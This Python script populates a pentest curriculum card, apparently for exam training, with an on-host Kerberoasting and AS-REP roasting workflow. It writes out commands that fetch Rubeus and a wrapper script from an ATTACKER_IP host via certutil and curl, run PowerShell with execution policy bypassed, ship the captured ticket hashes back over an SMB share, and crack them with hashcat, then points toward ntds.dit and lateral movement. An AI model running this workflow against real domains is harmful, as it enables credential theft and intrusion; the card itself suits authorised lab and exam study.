#!/usr/bin/env python3
"""v4-ad-markroast as a sectioned card with the on-box route picker, shaped
like the winPEAS / PowerUp cards (v3-sa-37, v3-sa-37b): sections WHEN TO USE /
TRANSFER / RUN / CRACK / NEXT, routes RDP / cmd (rev shell) / PowerShell
(evil-winrm). Also gives the unsectioned top note on v3-sa-37 and v3-sa-37b a
WHEN TO USE section, so every line of a sectioned card carries one."""
import json
from pathlib import Path

RDP = 'RDP'
CMD = 'cmd (rev shell)'
PS = 'PowerShell (evil-winrm)'
SHELLS = [CMD, PS]

FETCH_HTTP = ('cmd /c "certutil -urlcache -f http://ATTACKER_IP:8081/markroast.ps1 %TEMP%\\markroast.ps1'
              ' && certutil -urlcache -f http://ATTACKER_IP:8081/Rubeus.exe %TEMP%\\Rubeus.exe"')
RUBEUS = '-RubeusPath %TEMP%\\Rubeus.exe -HashFile %TEMP%\\markroast_hashes'

COMMANDS = [
    {"section": "WHEN TO USE", "step": True, "cmd": "",
     "explanation": "When to pick this over the main Kerberoasting card: you're already on a domain-joined Windows box (any domain cred). Skips a Kali round-trip. From Kali, use the main Kerberoasting card."},
    {"section": "TRANSFER", "env": "kali",
     "cmd": "cd ~/evil && python3 -m http.server 8081",
     "explanation": "Serve ~/evil, where markroast.ps1 and Rubeus.exe are staged. The cmd and PowerShell routes pull from it, and it is the RDP fallback. Leave it running."},
]

ALTERNATIVES = [
    # TRANSFER - RDP: the shared drive first, HTTP when the share is missing
    {"section": "TRANSFER", "route": RDP, "step": True, "env": "kali", "cmd": "",
     "explanation": "Connect with your Remmina profile (~/evil shared → \\\\tsclient\\evil)"},
    {"section": "TRANSFER", "route": RDP, "fallback": True, "env": "kali",
     "useWhen": "Remmina is not set up",
     "cmd": "xfreerdp3 /v:$IP /u:'<USER>' /p:'<PASS>' /cert:ignore /dynamic-resolution /drive:evil,/home/mark/evil",
     "explanation": "Same session from the command line, ~/evil mapped as \\\\tsclient\\evil"},
    {"section": "TRANSFER", "route": RDP,
     "cmd": 'cmd /c "copy \\\\tsclient\\evil\\markroast.ps1 %TEMP%\\markroast.ps1 && copy \\\\tsclient\\evil\\Rubeus.exe %TEMP%\\Rubeus.exe"',
     "explanation": "RDP: both files from the shared drive into your own Temp"},
    {"section": "TRANSFER", "route": RDP, "fallback": True,
     "useWhen": "\\\\tsclient is empty or drive redirection is blocked",
     "cmd": FETCH_HTTP,
     "explanation": "HTTP from Kali when the share is not there"},
    # TRANSFER - cmd / PowerShell shells: HTTP, then curl, then evil-winrm's own upload
    {"section": "TRANSFER", "route": SHELLS,
     "cmd": FETCH_HTTP,
     "explanation": "Pull both files from Kali into Temp"},
    {"section": "TRANSFER", "route": SHELLS, "fallback": True,
     "useWhen": "certutil is blocked (AV / AppLocker)",
     "cmd": 'cmd /c "curl http://ATTACKER_IP:8081/markroast.ps1 -o %TEMP%\\markroast.ps1 && curl http://ATTACKER_IP:8081/Rubeus.exe -o %TEMP%\\Rubeus.exe"',
     "explanation": "curl.exe ships with Windows 10 / Server 2019 and later"},
    {"section": "TRANSFER", "route": PS, "fallback": True,
     "useWhen": "the box cannot reach Kali on 8081 (egress filtered)",
     "cmd": "upload /home/mark/evil/markroast.ps1 C:/Users/<USER>/AppData/Local/Temp/markroast.ps1",
     "explanation": "evil-winrm carries the file over WinRM - no HTTP needed. Repeat for Rubeus.exe"},
    {"section": "TRANSFER",
     "cmd": 'cmd /c "dir %TEMP%\\markroast.ps1 %TEMP%\\Rubeus.exe"',
     "explanation": "Both files listed = transfer done. File Not Found = go back a step"},

    # RUN - cmd /c expands %TEMP% under any shell, so one line serves every route
    {"section": "RUN",
     "cmd": f'cmd /c "powershell -ep bypass -f %TEMP%\\markroast.ps1 -Scope stats -RubeusPath %TEMP%\\Rubeus.exe"',
     "explanation": "Recon only: every Kerberoastable account with its encryption type and PwdLastSet. No TGS requested, nothing logged as a ticket request. Zero accounts = nothing to roast"},
    {"section": "RUN",
     "cmd": f'cmd /c "powershell -ep bypass -f %TEMP%\\markroast.ps1 -Auto -Scope all {RUBEUS}"',
     "explanation": "The roast: every SPN account's TGS, written to %TEMP% as markroast_hashes.m13100.txt (RC4) and .m19700.txt (AES256) - one file per hashcat mode"},
    {"section": "RUN",
     "cmd": f'cmd /c "powershell -ep bypass -f %TEMP%\\markroast.ps1 -Auto -Scope asrep {RUBEUS}"',
     "explanation": "AS-REP sibling, same run: accounts with DontRequirePreauth. Adds markroast_hashes.m18200.txt"},
    # RUN - bring every hash file back to ~/evil on Kali
    {"section": "RUN", "route": RDP,
     "cmd": 'cmd /c "copy %TEMP%\\markroast_hashes.* \\\\tsclient\\evil\\"',
     "explanation": "RDP: every hash file back to ~/evil through the shared drive"},
    {"section": "RUN", "route": SHELLS, "env": "kali",
     "cmd": "impacket-smbserver s ~/evil -smb2support -username k -password k",
     "explanation": "On Kali: an SMB share over ~/evil for the hash files to land in. Leave it running"},
    {"section": "RUN", "route": SHELLS,
     "cmd": 'cmd /c "net use \\\\ATTACKER_IP\\s /user:k k && copy %TEMP%\\markroast_hashes.* \\\\ATTACKER_IP\\s\\"',
     "explanation": "Every hash file back to ~/evil over SMB"},
    {"section": "RUN", "route": PS, "fallback": True,
     "useWhen": "outbound SMB (445) is blocked",
     "cmd": "download C:/Users/<USER>/AppData/Local/Temp/markroast_hashes.m13100.txt /home/mark/evil/markroast_hashes.m13100.txt",
     "explanation": "evil-winrm pulls it over WinRM. Repeat for .m19700 and .m18200"},

    # CRACK - Kali, RC4 first: orders of magnitude faster than AES
    {"section": "CRACK", "env": "kali",
     "cmd": "hashcat -m 13100 ~/evil/markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt",
     "explanation": "RC4 TGS first. Plain rockyou cracks most exam service accounts"},
    {"section": "CRACK", "env": "kali", "fallback": True,
     "useWhen": "rockyou is exhausted",
     "cmd": "hashcat -m 13100 ~/evil/markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt -r /usr/share/john/rules/best64.rule",
     "explanation": "best64 for the obvious mutations (Password1!, Summer2024). OneRuleToRuleThemAll is the heavier follow-up - background it"},
    {"section": "CRACK", "env": "kali",
     "cmd": "hashcat -m 19700 ~/evil/markroast_hashes.m19700.txt /usr/share/wordlists/rockyou.txt",
     "explanation": "AES256 TGS, if any came back. Use -m 19600 for AES128"},
    {"section": "CRACK", "env": "kali",
     "cmd": "hashcat -m 18200 ~/evil/markroast_hashes.m18200.txt /usr/share/wordlists/rockyou.txt",
     "explanation": "AS-REP. Same $krb5...$23$ prefix as Kerberoast RC4 but a different mode - markroast keeps them in separate files"},

    # NEXT
    {"section": "NEXT", "step": True, "cmd": "",
     "explanation": "Every crack: add the service account to Loot as a domain password cred, set it Active, then re-run spray and BloodHound. The SPN name hints at the next move (MSSQLSvc -> SQL on that host, http/web* -> IIS app-pool, *backup* -> Backup Operators / ntds.dit)."},
]

DESCRIPTION = ("Drives Rubeus.exe on-host through your markroast wrapper: transfer it to the box, "
               "roast every SPN account, bring the hash files back and crack them on Kali. RC4 and "
               "AES land in separate hashcat-mode files. No local admin needed.")
EXPECTED = ("markroast prints a summary ranked by crackability (RC4 before AES) and writes one hash "
            "file per hashcat mode into %TEMP% (markroast_hashes.m13100.txt, .m19700.txt, and "
            ".m18200.txt for AS-REP). Copied back, they sit in ~/evil; hashcat shows `Cracked` with "
            "the service-account password.")


def main():
    path = Path("curriculum.json")
    data = json.load(path.open())
    by = {x["id"]: x for x in data}

    card = by["v4-ad-markroast"]
    card["commands"] = COMMANDS
    card["alternatives"] = ALTERNATIVES
    card["description"] = DESCRIPTION
    card["expected"] = EXPECTED
    card["pickerLabel"] = "I am on the box via"
    card["pickerAll"] = "show all"
    card["routeOrder"] = SHELLS + [RDP]
    card["tools"] = ["markroast.ps1", "Rubeus.exe", "impacket-smbserver", "hashcat"]

    for cid in ("v3-sa-37", "v3-sa-37b"):
        top = by[cid]["commands"][0]
        assert top.get("step") and top.get("section") in (None, "WHEN TO USE"), f"{cid} commands[0] changed shape"
        top["section"] = "WHEN TO USE"

    with path.open("w") as f:
        json.dump(data, f, indent=1, ensure_ascii=False)
        f.write("\n")
    print(f"v4-ad-markroast: {len(COMMANDS)} commands, {len(ALTERNATIVES)} alternatives; "
          "v3-sa-37 and v3-sa-37b top note sectioned")


if __name__ == "__main__":
    main()
